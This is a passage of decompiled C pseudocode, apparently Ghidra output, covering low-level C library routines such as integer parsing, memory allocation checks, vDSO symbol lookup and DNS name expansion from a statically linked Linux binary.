      puVar9 = (undefined4 *)FUN_00402840();
      *puVar9 = 0x16;
      return 0;
    }
    pbVar2 = *(byte **)(param_1 + 8);
    if (pbVar2 == *(byte **)(param_1 + 0xb8)) {
      uVar4 = FUN_0040f500(param_1);
    }
    else {
      *(byte **)(param_1 + 8) = pbVar2 + 1;
      uVar4 = (uint)*pbVar2;
    }
    if ((uVar4 | 0x20) != 0x78) {
      uVar7 = (ulong)(byte)(&DAT_004142e1)[(int)uVar4];
      if (param_2 == 0) {
        bVar10 = 3;
        param_2 = 8;
      }
      else {
        bVar10 = 4;
        param_2 = 0x10;
      }
      if ((byte)(&DAT_004142e1)[(int)uVar4] < param_2) goto LAB_0040ef54;
LAB_0040f075:
      uVar12 = 0;
      goto LAB_0040f080;
    }
    pbVar2 = *(byte **)(param_1 + 8);
    if (pbVar2 == *(byte **)(param_1 + 0xb8)) {
      uVar4 = FUN_0040f500(param_1);
    }
    else {
      *(byte **)(param_1 + 8) = pbVar2 + 1;
      uVar4 = (uint)*pbVar2;
    }
    bVar10 = (&DAT_004142e1)[(int)uVar4];
    if (0xf < bVar10) {
      if (*(long *)(param_1 + 0xc0) < 0) {
        if (param_3 != 0) {
          return 0;
        }
      }
      else {
        if (param_3 != 0) {
          *(long *)(param_1 + 8) = *(long *)(param_1 + 8) + -2;
          return 0;
        }
        *(long *)(param_1 + 8) = *(long *)(param_1 + 8) + -1;
      }
      FUN_0040f4c0(param_1,0);
      return 0;
    }
LAB_0040ef49:
    uVar7 = (ulong)bVar10;
    bVar10 = 4;
    param_2 = 0x10;
LAB_0040ef54:
    uVar12 = 0;
    do {
      pbVar2 = *(byte **)(param_1 + 8);
      uVar4 = (int)uVar12 << (bVar10 & 0x1f) | (uint)uVar7;
      uVar12 = (ulong)uVar4;
      if (pbVar2 == *(byte **)(param_1 + 0xb8)) {
        uVar15 = FUN_0040f500(param_1);
      }
      else {
        *(byte **)(param_1 + 8) = pbVar2 + 1;
        uVar15 = (uint)*pbVar2;
      }
      lVar6 = (long)(int)uVar15;
      bVar1 = (&DAT_004142e1)[lVar6];
      uVar7 = (ulong)bVar1;
    } while ((bVar1 < param_2) && (uVar4 < 0x8000000));
    if (bVar1 < param_2) {
      do {
        if (0xffffffffffffffffU >> (bVar10 & 0x3f) < uVar12) {
          uVar4 = (uint)(byte)(&DAT_004142e1)[lVar6];
          goto LAB_0040f192;
        }
        pbVar2 = *(byte **)(param_1 + 8);
        uVar12 = uVar12 << (bVar10 & 0x3f) | uVar7;
        if (pbVar2 == *(byte **)(param_1 + 0xb8)) {
          uVar4 = FUN_0040f500(param_1);
        }
        else {
          *(byte **)(param_1 + 8) = pbVar2 + 1;
          uVar4 = (uint)*pbVar2;
        }
        lVar6 = (long)(int)uVar4;
        uVar7 = (ulong)(byte)(&DAT_004142e1)[lVar6];
      } while ((byte)(&DAT_004142e1)[lVar6] < param_2);
    }
  }
  else {
    uVar7 = (ulong)(byte)(&DAT_004142e1)[(int)uVar4];
    if (param_2 <= (byte)(&DAT_004142e1)[(int)uVar4]) goto LAB_0040ee88;
    if (param_2 == 10) {
LAB_0040ee18:
      if (9 < uVar4 - 0x30) goto LAB_0040f075;
      uVar12 = 0;
      do {
        uVar15 = (uVar4 - 0x30) + (int)uVar12 * 10;
        uVar12 = (ulong)uVar15;
        pbVar2 = *(byte **)(param_1 + 8);
        if (pbVar2 == *(byte **)(param_1 + 0xb8)) {
          uVar4 = FUN_0040f500(param_1);
        }
        else {
          *(byte **)(param_1 + 8) = pbVar2 + 1;
          uVar4 = (uint)*pbVar2;
        }
        uVar13 = uVar4 - 0x30;
      } while ((uVar13 < 10) && (uVar15 < 0x19999999));
      uVar7 = uVar12;
      if (uVar13 < 10) {
        do {
          uVar12 = (long)(int)uVar13 + uVar7 * 10;
          if (CARRY8((long)(int)uVar13,uVar7 * 10)) goto LAB_0040f26d;
          pbVar2 = *(byte **)(param_1 + 8);
          if (pbVar2 == *(byte **)(param_1 + 0xb8)) {
            uVar4 = FUN_0040f500(param_1);
          }
          else {
            *(byte **)(param_1 + 8) = pbVar2 + 1;
            uVar4 = (uint)*pbVar2;
          }
          uVar13 = uVar4 - 0x30;
          if (9 < uVar13) goto LAB_0040f080;
          uVar7 = uVar12;
        } while (uVar12 < 0x199999999999999a);
        if (uVar13 < 10) {
LAB_0040f26d:
          param_2 = 10;
          uVar4 = (uint)(byte)(&DAT_004142e1)[(int)uVar4];
          uVar12 = uVar7;
LAB_0040f192:
          if (uVar4 < param_2) {
            do {
              while (pbVar2 = *(byte **)(param_1 + 8), pbVar2 != *(byte **)(param_1 + 0xb8)) {
                *(byte **)(param_1 + 8) = pbVar2 + 1;
                if (param_2 <= (byte)(&DAT_004142e1)[(int)(uint)*pbVar2]) goto LAB_0040f200;
              }
              iVar5 = FUN_0040f500(param_1);
            } while ((byte)(&DAT_004142e1)[iVar5] < param_2);
LAB_0040f200:
            puVar9 = (undefined4 *)FUN_00402840();
            *puVar9 = 0x22;
            if ((param_4 & 1) == 0) {
              if (-1 < *(long *)(param_1 + 0xc0)) {
                *(long *)(param_1 + 8) = *(long *)(param_1 + 8) + -1;
              }
              if (local_3c != 0) {
                return -param_4;
              }
              goto LAB_0040f2d8;
            }
            if (*(long *)(param_1 + 0xc0) < 0) {
              return param_4;
            }
            *(long *)(param_1 + 8) = *(long *)(param_1 + 8) + -1;
            local_3c = 0;
            uVar12 = param_4;
            goto LAB_0040f230;
          }
        }
      }
    }
    else {
      uVar12 = 0;
      if ((param_2 - 1 & param_2) == 0) {
        bVar10 = (&DAT_004142c0)[param_2 * 0x17 >> 5 & 7];
        goto LAB_0040ef54;
      }
      do {
        pbVar2 = *(byte **)(param_1 + 8);
        uVar4 = (int)uVar12 * param_2 + (int)uVar7;
        uVar12 = (ulong)uVar4;
        if (pbVar2 == *(byte **)(param_1 + 0xb8)) {
          iVar5 = FUN_0040f500(param_1);
          uVar14 = (ulong)iVar5;
        }
        else {
          *(byte **)(param_1 + 8) = pbVar2 + 1;
          uVar14 = (ulong)*pbVar2;
        }
        uVar7 = (ulong)(byte)(&DAT_004142e1)[uVar14];
        uVar15 = (uint)(byte)(&DAT_004142e1)[uVar14];
      } while ((uVar15 < param_2) && (uVar4 < 0x71c71c7));
      while (uVar15 < param_2) {
        auVar3._8_8_ = 0;
        auVar3._0_8_ = uVar12;
        uVar8 = SUB168(ZEXT416(param_2) * auVar3,0);
        if ((SUB168(ZEXT416(param_2) * auVar3,8) != 0) ||
           (uVar11 = uVar7 + uVar8, CARRY8(uVar7,uVar8))) {
          uVar4 = (uint)(byte)(&DAT_004142e1)[uVar14];
          goto LAB_0040f192;
        }
        pbVar2 = *(byte **)(param_1 + 8);
        if (pbVar2 == *(byte **)(param_1 + 0xb8)) {
          iVar5 = FUN_0040f500(param_1);
          uVar14 = (ulong)iVar5;
        }
        else {
          *(byte **)(param_1 + 8) = pbVar2 + 1;
          uVar14 = (ulong)*pbVar2;
        }
        uVar7 = (ulong)(byte)(&DAT_004142e1)[uVar14];
        uVar12 = uVar11;
        uVar15 = (uint)(byte)(&DAT_004142e1)[uVar14];
      }
    }
  }
LAB_0040f080:
  if (-1 < *(long *)(param_1 + 0xc0)) {
    *(long *)(param_1 + 8) = *(long *)(param_1 + 8) + -1;
  }
  if (uVar12 < param_4) {
    return (uVar12 ^ (long)local_3c) - (long)local_3c;
  }
  if ((param_4 & 1) == 0) {
    if (local_3c == 0) {
      puVar9 = (undefined4 *)FUN_00402840();
LAB_0040f2d8:
      *puVar9 = 0x22;
      return param_4 - 1;
    }
    local_3c = -1;
  }
  if (param_4 < uVar12) {
    puVar9 = (undefined4 *)FUN_00402840();
    *puVar9 = 0x22;
    return param_4;
  }
LAB_0040f230:
  return (uVar12 ^ (long)local_3c) - (long)local_3c;
}

// ---- FUN_0040f3c0 @ 0040f3c0 ----

void FUN_0040f3c0(undefined2 *param_1,uint param_2)

{
  char cVar1;
  bool bVar2;
  char *pcVar3;
  int iVar4;
  uint uVar5;
  ulong uVar6;
  uint uVar7;
  char *pcVar8;
  char *pcVar9;
  
  *param_1 = 0x702f;
  pcVar9 = "roc/self/fd/";
  uVar6 = 1;
  pcVar3 = (char *)(param_1 + 1);
  do {
    pcVar8 = pcVar3;
    cVar1 = *pcVar9;
    iVar4 = (int)uVar6;
    uVar6 = (ulong)(iVar4 + 1);
    pcVar9 = pcVar9 + 1;
    *pcVar8 = cVar1;
    pcVar3 = pcVar8 + 1;
  } while (cVar1 != '\0');
  uVar7 = param_2;
  if (param_2 == 0) {
    *pcVar8 = '0';
    *(undefined1 *)((long)param_1 + (ulong)(iVar4 + 2)) = 0;
    return;
  }
  do {
    uVar5 = (int)uVar6 + 1;
    uVar6 = (ulong)uVar5;
    bVar2 = 9 < uVar7;
    uVar7 = uVar7 / 10;
  } while (bVar2);
  *(undefined1 *)((long)param_1 + (ulong)uVar5) = 0;
  do {
    uVar6 = (ulong)((int)uVar6 - 1);
    *(char *)((long)param_1 + uVar6) = (char)param_2 + (char)(param_2 / 10) * -10 + '0';
    bVar2 = 9 < param_2;
    param_2 = param_2 / 10;
  } while (bVar2);
  return;
}

// ---- FUN_0040f4c0 @ 0040f4c0 ----

void FUN_0040f4c0(long param_1,long param_2)

{
  long lVar1;
  long lVar2;
  
  lVar1 = *(long *)(param_1 + 8);
  *(long *)(param_1 + 0xc0) = param_2;
  *(long *)(param_1 + 200) = *(long *)(param_1 + 0x58) - lVar1;
  lVar2 = *(long *)(param_1 + 0x10);
  if ((param_2 != 0) && (param_2 < lVar2 - lVar1)) {
    lVar2 = lVar1 + param_2;
  }
  *(long *)(param_1 + 0xb8) = lVar2;
  return;
}

// ---- FUN_0040f500 @ 0040f500 ----

undefined8 FUN_0040f500(long param_1)

{
  undefined8 uVar1;
  ulong uVar2;
  ulong uVar3;
  long lVar4;
  long lVar5;
  long lVar6;
  
  uVar3 = *(ulong *)(param_1 + 8);
  uVar2 = *(ulong *)(param_1 + 0x58);
  lVar6 = (uVar3 - uVar2) + *(long *)(param_1 + 200);
  if ((*(long *)(param_1 + 0xc0) == 0) || (lVar6 < *(long *)(param_1 + 0xc0))) {
    uVar1 = FUN_00410bf0(param_1);
    uVar3 = *(ulong *)(param_1 + 8);
    uVar2 = *(ulong *)(param_1 + 0x58);
    if (-1 < (int)uVar1) {
      lVar5 = *(long *)(param_1 + 0x10);
      if ((*(long *)(param_1 + 0xc0) != 0) &&
         (lVar4 = *(long *)(param_1 + 0xc0) - (lVar6 + 1), lVar4 < (long)(lVar5 - uVar3))) {
        lVar5 = uVar3 + lVar4;
      }
      *(long *)(param_1 + 0xb8) = lVar5;
      *(ulong *)(param_1 + 200) = (uVar2 - uVar3) + lVar6 + 1;
      if (uVar2 < uVar3) {
        return uVar1;
      }
      *(char *)(uVar3 - 1) = (char)uVar1;
      return uVar1;
    }
  }
  *(ulong *)(param_1 + 0xb8) = uVar3;
  *(undefined8 *)(param_1 + 0xc0) = 0xffffffffffffffff;
  *(ulong *)(param_1 + 200) = (uVar2 - uVar3) + lVar6;
  return 0xffffffff;
}

// ---- FUN_0040f5c0 @ 0040f5c0 ----

long FUN_0040f5c0(undefined8 param_1,undefined8 param_2)

{
  ushort uVar1;
  int iVar2;
  long *plVar3;
  long lVar4;
  long lVar5;
  long lVar6;
  int *piVar7;
  uint *puVar8;
  undefined8 *puVar9;
  uint *puVar10;
  uint *puVar11;
  ulong uVar12;
  uint *puVar13;
  uint *puVar14;
  uint *puVar15;
  uint *puVar16;
  uint *puVar17;
  uint *puVar18;
  uint *puVar19;
  
  lVar4 = *DAT_00416168;
  if (lVar4 == 0x21) {
    lVar4 = 8;
  }
  else {
    lVar6 = 0;
    do {
      lVar5 = lVar6;
      if (lVar4 == 0) {
        return 0;
      }
      lVar6 = lVar5 + 2;
      lVar4 = DAT_00416168[lVar6];
    } while (lVar4 != 0x21);
    lVar4 = lVar5 * 8 + 0x18;
  }
  lVar4 = *(long *)((long)DAT_00416168 + lVar4);
  if ((lVar4 != 0) && (uVar1 = *(ushort *)(lVar4 + 0x38), uVar1 != 0)) {
    puVar9 = (undefined8 *)0x0;
    uVar12 = 0;
    lVar6 = -1;
    piVar7 = (int *)(*(long *)(lVar4 + 0x20) + lVar4);
    do {
      while (*piVar7 == 1) {
        uVar12 = uVar12 + 1;
        lVar6 = (*(long *)(piVar7 + 2) + lVar4) - *(long *)(piVar7 + 4);
        piVar7 = (int *)((long)piVar7 + (ulong)*(ushort *)(lVar4 + 0x36));
        if (uVar12 == uVar1) goto LAB_0040f696;
      }
      if (*piVar7 == 2) {
        puVar9 = (undefined8 *)(*(long *)(piVar7 + 2) + lVar4);
      }
      uVar12 = uVar12 + 1;
      piVar7 = (int *)((long)piVar7 + (ulong)*(ushort *)(lVar4 + 0x36));
    } while (uVar12 != uVar1);
LAB_0040f696:
    if (((puVar9 != (undefined8 *)0x0) && (lVar6 != -1)) &&
       (puVar8 = (uint *)*puVar9, puVar8 != (uint *)0x0)) {
      plVar3 = puVar9 + 1;
      puVar17 = (uint *)0x0;
      puVar16 = (uint *)0x0;
      puVar11 = (uint *)0x0;
      puVar15 = (uint *)0x0;
      puVar18 = (uint *)0x0;
LAB_0040f6ef:
      do {
        puVar10 = (uint *)(*plVar3 + lVar6);
        puVar13 = puVar10;
        puVar14 = puVar15;
        puVar19 = puVar18;
        if (puVar8 != (uint *)0x6) {
          puVar13 = puVar11;
          if (puVar8 < (uint *)0x7) {
            puVar14 = puVar10;
            if ((puVar8 != (uint *)0x4) && (puVar14 = puVar15, puVar8 == (uint *)0x5)) {
              puVar16 = puVar10;
            }
          }
          else {
            puVar19 = puVar10;
            if (puVar8 != (uint *)0x6ffffff0) {
              if (puVar8 == (uint *)0x6ffffffc) {
                puVar17 = puVar10;
              }
              puVar8 = (uint *)plVar3[1];
              plVar3 = plVar3 + 2;
              puVar19 = puVar18;
              if (puVar8 == (uint *)0x0) break;
              goto LAB_0040f6ef;
            }
          }
        }
        puVar8 = (uint *)plVar3[1];
        plVar3 = plVar3 + 2;
        puVar11 = puVar13;
        puVar15 = puVar14;
        puVar18 = puVar19;
      } while (puVar8 != (uint *)0x0);
      if ((puVar16 != (uint *)0x0 && puVar13 != (uint *)0x0) && (puVar14 != (uint *)0x0)) {
        if (puVar17 == (uint *)0x0) {
          puVar19 = puVar8;
        }
        if (puVar14[1] != 0) {
          do {
            if (((((0x27U >> ((byte)puVar13[1] & 0xf) & 1) != 0) &&
                 ((0x406U >> ((byte)puVar13[1] >> 4) & 1) != 0)) &&
                (*(short *)((long)puVar13 + 6) != 0)) &&
               (iVar2 = FUN_0040d9c0(param_2,(ulong)*puVar13 + (long)puVar16), iVar2 == 0)) {
              if (puVar19 == (uint *)0x0) {
LAB_0040f8b1:
                return *(long *)(puVar13 + 2) + lVar6;
              }
              puVar11 = puVar17;
              while (((*puVar11 & 0x10000) != 0 ||
                     ((((ushort)puVar11[1] ^ *(ushort *)((long)puVar19 + (long)puVar8 * 2)) & 0x7fff
                      ) != 0))) {
                if (puVar11[4] == 0) goto LAB_0040f820;
                puVar11 = (uint *)((long)puVar11 + (ulong)puVar11[4]);
              }
              iVar2 = FUN_0040d9c0(param_1,(ulong)*(uint *)((long)puVar11 + (ulong)puVar11[3]) +
                                           (long)puVar16);
              if (iVar2 == 0) goto LAB_0040f8b1;
            }
LAB_0040f820:
            puVar8 = (uint *)((long)puVar8 + 1);
            puVar13 = puVar13 + 6;
          } while (puVar8 < (uint *)(ulong)puVar14[1]);
        }
      }
    }
  }
  return 0;
}

// ---- FUN_0040f900 @ 0040f900 ----

long FUN_0040f900(ulong param_1,ulong param_2)

{
  undefined1 auVar1 [16];
  undefined1 auVar2 [16];
  int iVar3;
  long lVar4;
  long lVar5;
  undefined4 *puVar6;
  ulong uVar7;
  long lVar8;
  
  if ((param_2 == 0) ||
     (auVar1._8_8_ = 0, auVar1._0_8_ = param_2, auVar2._8_8_ = 0, auVar2._0_8_ = param_1,
     SUB168(auVar1 * auVar2,8) == 0)) {
    param_2 = param_2 * param_1;
    lVar4 = thunk_FUN_00404190(param_2);
    if (lVar4 != 0) {
      if ((DAT_00416774 == 0) && (iVar3 = FUN_00404650(lVar4), iVar3 != 0)) {
        return lVar4;
      }
      if (0xfff < param_2) {
        lVar8 = lVar4 + param_2;
        uVar7 = (ulong)((uint)lVar8 & 0xfff);
LAB_0040f980:
        lVar5 = FUN_0040e277(lVar8 - uVar7,0);
        param_2 = lVar5 - lVar4;
        if (0xfff < param_2) {
          lVar8 = lVar5;
          do {
            if (*(long *)(lVar8 + -0x10) != 0 || *(long *)(lVar8 + -8) != 0) {
              uVar7 = (0x1000 - lVar5) + lVar8;
              break;
            }
            lVar8 = lVar8 + -0x10;
            uVar7 = 0;
          } while (lVar8 != lVar5 + -0x1000);
          goto LAB_0040f980;
        }
      }
      lVar4 = FUN_0040e277(lVar4,0,param_2);
      return lVar4;
    }
  }
  else {
    puVar6 = (undefined4 *)FUN_00402840();
    *puVar6 = 0xc;
  }
  return 0;
}

// ---- FUN_0040fa30 @ 0040fa30 ----

ulong FUN_0040fa30(ulong param_1,ulong param_2)

{
  int iVar1;
  char *pcVar2;
  undefined1 *puVar3;
  int iVar4;
  uint uVar5;
  ulong uVar6;
  ulong uVar7;
  ulong uVar8;
  undefined4 *puVar9;
  byte bVar10;
  int iVar11;
  byte bVar12;
  ulong uVar13;
  char cVar14;
  uint uVar15;
  long lVar16;
  long lVar17;
  
  if (param_1 == 0) {
    uVar13 = FUN_00404190(param_2);
    return uVar13;
  }
  if (0x7fffffffffffeffe < param_2) {
    puVar9 = (undefined4 *)FUN_00402840();
    *puVar9 = 0xc;
    return 0;
  }
  if ((param_1 & 0xf) != 0) {
    do {
    } while( true );
  }
  uVar13 = (ulong)*(ushort *)(param_1 - 2);
  uVar5 = *(byte *)(param_1 - 3) & 0x1f;
  uVar15 = *(byte *)(param_1 - 3) & 0x1f;
  if (*(char *)(param_1 - 4) != '\0') {
    if (*(ushort *)(param_1 - 2) != 0) {
      do {
      } while( true );
    }
    uVar13 = (ulong)*(int *)(param_1 - 8);
    if (*(int *)(param_1 - 8) < 0x10000) {
      do {
      } while( true );
    }
  }
  iVar11 = (int)uVar13;
  lVar16 = param_1 - (long)(iVar11 << 4);
  uVar8 = *(ulong *)(lVar16 + -0x10);
  if (lVar16 + -0x10 != *(long *)(uVar8 + 0x10)) {
    do {
    } while( true );
  }
  if ((*(byte *)(uVar8 + 0x20) & 0x1f) < uVar5) {
    do {
    } while( true );
  }
  if ((*(uint *)(uVar8 + 0x18) >> uVar15 & 1) != 0) {
    do {
    } while( true );
  }
  if ((*(uint *)(uVar8 + 0x1c) >> uVar15 & 1) != 0) {
    do {
    } while( true );
  }
  if (*(long *)(uVar8 & 0xfffffffffffff000) != DAT_004161e0) {
    do {
    } while( true );
  }
  uVar15 = *(ushort *)(uVar8 + 0x20) >> 6 & 0x3f;
  if ((byte)uVar15 < 0x30) {
    if (iVar11 < (int)(uVar5 * *(ushort *)(&DAT_00413dc0 + (ulong)uVar15 * 2))) {
      do {
      } while( true );
    }
    if ((int)((uVar5 + 1) * (uint)*(ushort *)(&DAT_00413dc0 + (ulong)uVar15 * 2)) <= iVar11) {
LAB_0040fb32:
      do {
      } while( true );
    }
    if (*(ulong *)(uVar8 + 0x20) < 0x1000) goto LAB_0040fba0;
LAB_0040fb3d:
    uVar6 = *(ulong *)(uVar8 + 0x20) & 0xfffffffffffff000;
    if ((uVar6 >> 4) - 1 < uVar13) {
      do {
      } while( true );
    }
    bVar10 = *(byte *)(param_1 - 3);
    bVar12 = bVar10 & 0x1f;
    if ((*(byte *)(uVar8 + 0x20) & 0x1f) == 0) {
      lVar16 = uVar6 - 0x10;
      goto LAB_0040fbc5;
    }
  }
  else {
    if ((~*(ushort *)(uVar8 + 0x20) & 0xfc0) != 0) goto LAB_0040fb32;
    if (0xfff < *(ulong *)(uVar8 + 0x20)) goto LAB_0040fb3d;
LAB_0040fba0:
    bVar10 = *(byte *)(param_1 - 3);
    bVar12 = bVar10 & 0x1f;
  }
  lVar16 = (long)(int)((uint)*(ushort *)
                              (&DAT_00413dc0 + (ulong)(*(ushort *)(uVar8 + 0x20) >> 6 & 0x3f) * 2)
                      << 4);
LAB_0040fbc5:
  lVar17 = *(long *)(uVar8 + 0x10) + 0x10 + (ulong)bVar12 * lVar16;
  pcVar2 = (char *)(lVar17 + -4 + lVar16);
  if (bVar10 < 0xa0) {
    uVar13 = (ulong)(bVar10 >> 5);
  }
  else {
    if (bVar10 >> 5 != 5) {
      do {
      } while( true );
    }
    uVar13 = (ulong)*(uint *)(pcVar2 + -4);
    if (uVar13 < 5) {
      do {
      } while( true );
    }
    if (pcVar2[-5] != '\0') {
      do {
      } while( true );
    }
  }
  uVar6 = (long)pcVar2 - param_1;
  if (uVar6 < uVar13) {
    do {
    } while( true );
  }
  if (pcVar2[-uVar13] == '\0') {
    if (*pcVar2 != '\0') {
      do {
      } while( true );
    }
    bVar10 = (byte)(*(ushort *)(uVar8 + 0x20) >> 6) & 0x3f;
    uVar7 = 0x1ffeb;
    if (uVar6 < 0x1ffec) {
      uVar7 = uVar6;
    }
    if (uVar7 < param_2) {
      if ((0x1ffeb < param_2) && (0x2f < bVar10)) {
        if ((~*(ushort *)(uVar8 + 0x20) & 0xfc0) != 0) {
          do {
          } while( true );
        }
        lVar17 = param_1 - lVar17;
        lVar16 = *(long *)(uVar8 + 0x10);
        uVar6 = lVar17 + 0x1013 + param_2 & 0xfffffffffffff000;
        if ((*(ulong *)(uVar8 + 0x20) & 0xfffffffffffff000) != uVar6) {
          lVar16 = FUN_00410040();
        }
        if (lVar16 != -1) {
          *(long *)(uVar8 + 0x10) = lVar16;
          uVar13 = lVar16 + 0x10 + lVar17;
          cVar14 = '\0';
          *(ulong *)(uVar8 + 0x20) = (uint)*(undefined8 *)(uVar8 + 0x20) & 0xfff | uVar6;
          puVar3 = (undefined1 *)(lVar16 + 0x10 + (uVar6 - 0x14));
          *puVar3 = 0;
          iVar11 = ((int)(uVar6 - 0x14) - (int)lVar17) - (int)param_2;
          if (iVar11 != 0) {
            puVar3[-iVar11] = 0;
            if (iVar11 < 5) {
              cVar14 = (char)iVar11 * ' ';
            }
            else {
              *(int *)(puVar3 + -4) = iVar11;
              cVar14 = -0x60;
              puVar3[-5] = 0;
            }
          }
          *(byte *)(uVar13 - 3) = (*(byte *)(uVar13 - 3) & 0x1f) + cVar14;
          return uVar13;
        }
      }
    }
    else {
      uVar8 = param_2 + 3 >> 4;
      if (param_2 + 3 < 0xa0) {
        iVar11 = (int)uVar8 + 1;
      }
      else {
        uVar8 = uVar8 + 1;
        uVar5 = (uint)(uVar8 >> 2) & 0x3fffffff | (uint)(uVar8 >> 1) & 0x7fffffff;
        uVar5 = uVar5 | uVar5 >> 2;
        uVar5 = uVar5 | uVar5 >> 4;
        uVar5 = uVar5 | uVar5 >> 8;
        iVar1 = (char)(&DAT_00414400)[(~uVar5 & uVar5 + 1) * 0x76be629 >> 0x1b] * 4;
        iVar11 = iVar1 + -3;
        iVar4 = iVar1 + -4;
        if (*(ushort *)(&DAT_00413dc0 + (long)(iVar1 + -3) * 2) < uVar8) {
          iVar11 = iVar1 + -1;
          iVar4 = iVar1 + -2;
        }
        if (*(ushort *)(&DAT_00413dc0 + (long)iVar4 * 2) < uVar8) {
          iVar11 = iVar4 + 2;
        }
      }
      if ((int)(uint)bVar10 <= iVar11) {
        cVar14 = '\0';
        iVar11 = (int)uVar6 - (int)param_2;
        if (iVar11 != 0) {
          pcVar2[-iVar11] = '\0';
          if (iVar11 < 5) {
            cVar14 = (char)iVar11 * ' ';
          }
          else {
            *(int *)(pcVar2 + -4) = iVar11;
            cVar14 = -0x60;
            pcVar2[-5] = '\0';
          }
        }
        *(byte *)(param_1 - 3) = (*(byte *)(param_1 - 3) & 0x1f) + cVar14;
        return param_1;
      }
    }
    uVar8 = FUN_00404190(param_2);
    if (uVar8 == 0) {
      return 0;
    }
    uVar13 = (long)(pcVar2 + -uVar13) - param_1;
    if (uVar13 <= param_2) {
      param_2 = uVar13;
    }
    FUN_0040e220(uVar8,param_1,param_2);
    FUN_004030d0(param_1);
    return uVar8;
  }
  do {
  } while( true );
}

// ---- FUN_0040ff10 @ 0040ff10 ----

uint FUN_0040ff10(void)

{
  uint uVar1;
  ulong in_stack_00000008;
  ushort in_stack_00000010;
  
  if ((in_stack_00000010 & 0x7fff) == 0 && -1 < (long)in_stack_00000008) {
    return 3 - (in_stack_00000008 == 0);
  }
  uVar1 = (int)((long)in_stack_00000008 >> 0x3f) * -4;
  if (((in_stack_00000010 & 0x7fff) == 0x7fff) && (uVar1 = 0, (long)in_stack_00000008 < 0)) {
    return (uint)((in_stack_00000008 & 0x7fffffffffffffff) == 0);
  }
  return uVar1;
}

// ---- FUN_0040ff80 @ 0040ff80 ----

ushort FUN_0040ff80(void)

{
  ushort in_stack_00000010;
  
  return in_stack_00000010 >> 0xf;
}

// ---- FUN_0040ffa0 @ 0040ffa0 ----
undefined1  [16] FUN_0040ffa0(int *param_1)

{
  longdouble lVar1;
  undefined1 auVar2 [16];
  undefined1 auVar3 [16];
  undefined1 auVar4 [16];
  undefined8 in_stack_00000008;
  ushort uStack0000000000000010;
  undefined6 uStack_2e;
  
  auVar4._8_8_ = _uStack0000000000000010 & 0xffff7fff;
  if ((_uStack0000000000000010 & 0x7fff) == 0) {
    if ((longdouble)CONCAT28(uStack0000000000000010,in_stack_00000008) != (longdouble)0) {
      lVar1 = (longdouble)_DAT_00413f1c;
      FUN_0040ffa0();
      *param_1 = *param_1 + -0x78;
      auVar2._10_6_ = uStack_2e;
      auVar2._0_10_ = (longdouble)CONCAT28(uStack0000000000000010,in_stack_00000008) * lVar1;
      return auVar2;
    }
    *param_1 = 0;
  }
  else if ((uStack0000000000000010 & 0x7fff) != 0x7fff) {
    auVar3._8_4_ = ((uint)_uStack0000000000000010 & 0x7fff) - 0x3ffe;
    auVar3._0_8_ = _uStack0000000000000010 & 0xffffffffffff8000 | 0x3ffe;
    *param_1 = auVar3._8_4_;
    auVar3._12_4_ = 0;
    return auVar3;
  }
  auVar4._0_8_ = _uStack0000000000000010;
  return auVar4;
}

// ---- FUN_00410040 @ 00410040 ----

undefined8
FUN_00410040(undefined8 param_1,undefined8 param_2,ulong param_3,ulong param_4,undefined8 param_5)

{
  long lVar1;
  undefined8 uVar2;
  undefined4 *puVar3;
  long in_FS_OFFSET;
  
  lVar1 = *(long *)(in_FS_OFFSET + 0x28);
  if (param_3 < 0x7fffffffffffffff) {
    uVar2 = 0;
    if ((param_4 & 2) != 0) {
      FUN_00404e70();
      param_4 = param_4 & 0xffffffff;
      uVar2 = param_5;
    }
    syscall();
    uVar2 = FUN_00402b60(0x19,param_2,param_3,param_4,uVar2);
  }
  else {
    puVar3 = (undefined4 *)FUN_00402840();
    *puVar3 = 0xc;
    uVar2 = 0xffffffffffffffff;
  }
  if (lVar1 == *(long *)(in_FS_OFFSET + 0x28)) {
    return uVar2;
  }
  FUN_004027a0();
}

// ---- FUN_00410100 @ 00410100 ----

void FUN_00410100(undefined8 param_1,undefined8 param_2,undefined8 param_3)

{
  undefined8 local_10;
  
  local_10 = param_2;
  FUN_00411c80(param_1,&local_10,param_3,0);
  return;
}

// ---- FUN_00410120 @ 00410120 ----

undefined8 FUN_00410120(long param_1,undefined8 param_2)

{
  undefined8 uVar1;
  
  if (param_1 != 0) {
    uVar1 = FUN_004120e0(param_1,param_2,0);
    return uVar1;
  }
  return 0;
}

// ---- FUN_00410150 @ 00410150 ----

void FUN_00410150(undefined8 param_1,undefined8 param_2,undefined4 param_3,undefined8 param_4)

{
  syscall();
  FUN_00402b60(0x31,param_2,param_3,param_4,0,0);
  return;
}

// ---- FUN_00410180 @ 00410180 ----

int FUN_00410180(long param_1,byte *param_2,byte *param_3,undefined1 *param_4,int param_5)

{
  byte bVar1;
  byte *pbVar2;
  byte *pbVar3;
  ulong uVar4;
  uint uVar5;
  long lVar6;
  undefined1 *puVar7;
  long lVar8;
  ulong uVar9;
  int iVar10;
  long lVar11;
  
  if ((param_3 == param_2) || (param_5 < 1)) {
    return -1;
  }
  lVar11 = (long)param_2 - param_1;
  if (0 < lVar11) {
    iVar10 = -1;
    if (0xfe < param_5) {
      param_5 = 0xfe;
    }
    lVar8 = 0;
    pbVar3 = param_3;
    puVar7 = param_4;
    do {
      while( true ) {
        bVar1 = *pbVar3;
        uVar5 = (uint)bVar1;
        if (0x3f < bVar1) break;
        if (bVar1 == 0) {
          *puVar7 = 0;
          if (iVar10 < 0) {
            return ((int)pbVar3 + 1) - (int)param_3;
          }
          return iVar10;
        }
        if (param_4 == puVar7) {
          uVar9 = (ulong)bVar1;
          if ((long)param_2 - (long)(pbVar3 + 1) <= (long)uVar9) {
            return -1;
          }
          if ((long)param_5 <= (long)uVar9) {
            return -1;
          }
        }
        else {
          *puVar7 = 0x2e;
          pbVar2 = pbVar3 + 1;
          bVar1 = *pbVar3;
          uVar9 = (ulong)bVar1;
          uVar5 = (uint)bVar1;
          if ((long)param_2 - (long)pbVar2 <= (long)uVar9) {
            return -1;
          }
          puVar7 = puVar7 + 1;
          if ((long)(param_4 + ((long)param_5 - (long)puVar7)) <= (long)uVar9) {
            return -1;
          }
          if (bVar1 == 0) goto LAB_00410222;
        }
        uVar4 = 0;
        do {
          puVar7[uVar4] = pbVar3[uVar4 + 1];
          uVar4 = uVar4 + 1;
        } while (uVar4 != uVar9);
        lVar8 = lVar8 + 2;
        puVar7 = puVar7 + (long)(int)(uVar5 - 1) + 1;
        pbVar3 = pbVar3 + (long)(int)(uVar5 - 1) + 2;
        if (lVar11 <= lVar8) {
          return -1;
        }
      }
